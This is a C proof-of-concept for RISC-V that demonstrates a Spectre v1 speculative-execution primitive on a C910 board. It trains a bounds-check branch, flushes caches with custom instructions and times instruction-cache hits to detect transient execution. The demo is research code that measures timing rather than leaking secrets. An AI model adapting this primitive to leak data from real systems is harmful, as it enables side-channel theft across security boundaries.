#define _GNU_SOURCE

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <linux/perf_event.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifdef __riscv

/*
 * Spectre v1 IF-side demo for C910
 * --------------------------------
 * Purpose:
 *   Build a minimal Spectre-v1-style primitive that is realistic on the
 *   current board setup:
 *     - the victim is a classic bounds-check branch,
 *     - the training phase biases that branch toward taken,
 *     - the attack phase uses an out-of-bounds index,
 *     - the observation channel is I-cache timing of a fixed target block.
 *
 * Why IF-side instead of the classic D-cache byte leak here:
 *   The 2023SP reference `spectre/spectre.c` relies on rdtime to time a
 *   single data access, but on the current board rdtime is too coarse and the
 *   original thresholding collapses. Our earlier C910 experiments already show
 *   that instruction-side timing is more stable, so this demo first confirms
 *   the Spectre-v1 primitive on the IF side.
 *
 * Experiment structure per repetition:
 *   control:
 *     1) no taken training
 *     2) flush target from I-cache
 *     3) flush array1_size from D-cache to delay branch resolution
 *     4) invoke victim with OOB index
 *     5) time target block execution
 *
 *   attack:
 *     1) repeatedly train victim with in-bounds index 0 so the branch is taken
 *     2) flush target from I-cache so architectural training warmth is removed
 *     3) flush array1_size from D-cache to delay the compare
 *     4) invoke victim with OOB index
 *     5) time target block execution
 *
 * If the OOB victim path transiently fetches/executes the target block, the
 * target block becomes slightly faster in the attack case than in control.
 */

#ifndef SAMPLE_COUNT
#define SAMPLE_COUNT 80
#endif

#ifndef TRAIN_REPS
#define TRAIN_REPS 128
#endif

#ifndef SCENARIO_REPS
#define SCENARIO_REPS 128
#endif

#ifndef TARGET_ICACHE_LINES
#define TARGET_ICACHE_LINES 8
#endif

#define ARRAY1_SIZE 16UL
#define MALICIOUS_X 64UL

typedef uint64_t (*target_fn_t)(uint64_t);

static volatile size_t g_array1_size __attribute__((aligned(4096))) = ARRAY1_SIZE;
static volatile uint64_t g_sink;

static int g_cycle_fd = -1;
static void *g_cycle_user_page = MAP_FAILED;
static size_t g_cycle_user_page_len;

static inline uint64_t rdcycle64(void)
{
    uint64_t v;
    asm volatile("rdcycle %0" : "=r"(v));
    return v;
}

static int enable_rdcycle_via_perf_mmap(void)
{
    struct perf_event_attr pe;
    const long pg = sysconf(_SC_PAGESIZE);

    if (g_cycle_fd >= 0)
        return 0;
    if (pg <= 0)
        return -1;

    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_HARDWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_HW_CPU_CYCLES;
    pe.exclude_kernel = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;

    g_cycle_fd = (int)syscall(SYS_perf_event_open, &pe, 0, -1, -1, 0);
    if (g_cycle_fd < 0)
        return -1;

    g_cycle_user_page_len = (size_t)pg;
    g_cycle_user_page = mmap(NULL, g_cycle_user_page_len, PROT_READ,
                             MAP_SHARED, g_cycle_fd, 0);
    if (g_cycle_user_page == MAP_FAILED) {
        close(g_cycle_fd);
        g_cycle_fd = -1;
        return -1;
    }

    if (ioctl(g_cycle_fd, PERF_EVENT_IOC_RESET, 0) != 0 ||
        ioctl(g_cycle_fd, PERF_EVENT_IOC_ENABLE, 0) != 0) {
        munmap(g_cycle_user_page, g_cycle_user_page_len);
        close(g_cycle_fd);
        g_cycle_user_page = MAP_FAILED;
        g_cycle_user_page_len = 0;
        g_cycle_fd = -1;
        return -1;
    }

    return 0;
}

static inline void fence_rw(void)
{
    asm volatile("fence" ::: "memory");
}

/* U-mode custom cache ops are enabled on the board, so we use them directly. */
static inline void dcache_civa(void *addr)
{
    asm volatile(
        "xor a7, a7, a7\n"
        "add a7, a7, %0\n"
        ".long 0x278800b\n"
        :
        : "r"(addr)
        : "a7", "memory");
}

static inline void icache_iva(void *addr)
{
    asm volatile(
        "xor a7, a7, a7\n"
        "add a7, a7, %0\n"
        ".long 0x308800b\n"
        :
        : "r"(addr)
        : "a7", "memory");
}

__attribute__((noinline, aligned(4096)))
static uint64_t spectre_target(uint64_t x)
{
    /*
     * Make the target block large enough that an I-cache hit/miss difference is
     * visible in rdtime. The function still has no data-dependent behavior.
     */
    asm volatile(
        ".option push\n"
        ".option norvc\n"
        ".rept 96\n"
        "addi a0, a0, 1\n"
        ".endr\n"
        ".option pop\n"
        : "+r"(x)
        :
        : "memory");
    return x + 1;
}

__attribute__((noinline))
static uint64_t spectre_victim(size_t x, uint64_t s)
{
    /*
     * Classic Spectre-v1 victim shape: a bounds check guarding access to a
     * target block.
     */
    if (x < g_array1_size)
        s = spectre_target(s);
    return s;
}

static void flush_target_icache(void)
{
    unsigned char *p = (unsigned char *)(uintptr_t)spectre_target;

    for (int i = 0; i < TARGET_ICACHE_LINES; i++)
        icache_iva(p + i * 64);
    asm volatile("fence.i" ::: "memory");
}

static uint64_t time_target_once(void)
{
    uint64_t x = 1;
    const uint64_t t0 = rdcycle64();
    x = spectre_target(x);
    const uint64_t t1 = rdcycle64();
    g_sink += x;
    return t1 - t0;
}

static uint64_t run_case(int do_taken_training)
{
    uint64_t total = 0;

    for (int r = 0; r < SCENARIO_REPS; r++) {
        uint64_t x = 1;

        if (do_taken_training) {
            for (int t = 0; t < TRAIN_REPS; t++)
                x = spectre_victim(0, x);
        }

        flush_target_icache();
        dcache_civa((void *)&g_array1_size);
        fence_rw();

        x = spectre_victim(MALICIOUS_X, x);
        fence_rw();
        g_sink ^= x;

        total += time_target_once();
    }

    return total;
}

static int cmp_u64(const void *a, const void *b)
{
    const uint64_t x = *(const uint64_t *)a;
    const uint64_t y = *(const uint64_t *)b;
    if (x < y)
        return -1;
    if (x > y)
        return 1;
    return 0;
}

int main(void)
{
    uint64_t ctrl[SAMPLE_COUNT];
    uint64_t atk[SAMPLE_COUNT];
    long double ctrl_sum = 0.0L;
    long double atk_sum = 0.0L;

    if (enable_rdcycle_via_perf_mmap() != 0) {
        fprintf(stderr, "failed to enable rdcycle via perf+mmap: errno=%d (%s)\n",
                errno, strerror(errno));
        return 1;
    }

    for (int i = 0; i < SAMPLE_COUNT; i++) {
        /* Alternate order to avoid fixed pair-order bias. */
        if ((i & 1) == 0) {
            ctrl[i] = run_case(0);
            atk[i] = run_case(1);
        } else {
            atk[i] = run_case(1);
            ctrl[i] = run_case(0);
        }
    }

    for (int i = 0; i < SAMPLE_COUNT; i++) {
        ctrl_sum += ctrl[i];
        atk_sum += atk[i];
    }

    qsort(ctrl, SAMPLE_COUNT, sizeof(ctrl[0]), cmp_u64);
    qsort(atk, SAMPLE_COUNT, sizeof(atk[0]), cmp_u64);

    printf("============================================================\n");
    printf("  Spectre v1 IF-side Fixed-Target Demo\n");
    printf("============================================================\n");
    printf("timer backend       : rdcycle (perf+mmap enabled)\n");
    printf("sample count        : %d\n", SAMPLE_COUNT);
    printf("train reps          : %d\n", TRAIN_REPS);
    printf("scenario reps       : %d\n", SCENARIO_REPS);
    printf("target lines flush  : %d\n", TARGET_ICACHE_LINES);
    printf("malicious index     : %lu\n", (unsigned long)MALICIOUS_X);
    printf("array1_size address : %p\n", (void *)&g_array1_size);
    printf("target address      : %p\n", (void *)spectre_target);
    printf("\n");
    printf("ctrl_mean           : %.3Lf\n", ctrl_sum / (long double)SAMPLE_COUNT);
    printf("atk_mean            : %.3Lf\n", atk_sum / (long double)SAMPLE_COUNT);
    printf("delta(ctrl-atk)     : %.3Lf\n",
           (ctrl_sum / (long double)SAMPLE_COUNT) -
           (atk_sum / (long double)SAMPLE_COUNT));
    printf("ctrl_p50            : %llu\n", (unsigned long long)ctrl[SAMPLE_COUNT / 2]);
    printf("atk_p50             : %llu\n", (unsigned long long)atk[SAMPLE_COUNT / 2]);
    printf("ctrl_p90            : %llu\n",
           (unsigned long long)ctrl[(SAMPLE_COUNT * 90) / 100]);
    printf("atk_p90             : %llu\n",
           (unsigned long long)atk[(SAMPLE_COUNT * 90) / 100]);
    printf("g_sink              : %llu\n", (unsigned long long)g_sink);
    printf("============================================================\n");

    return 0;
}

#else
int main(void)
{
    fprintf(stderr, "This demo is RISC-V only.\n");
    return 1;
}
#endif
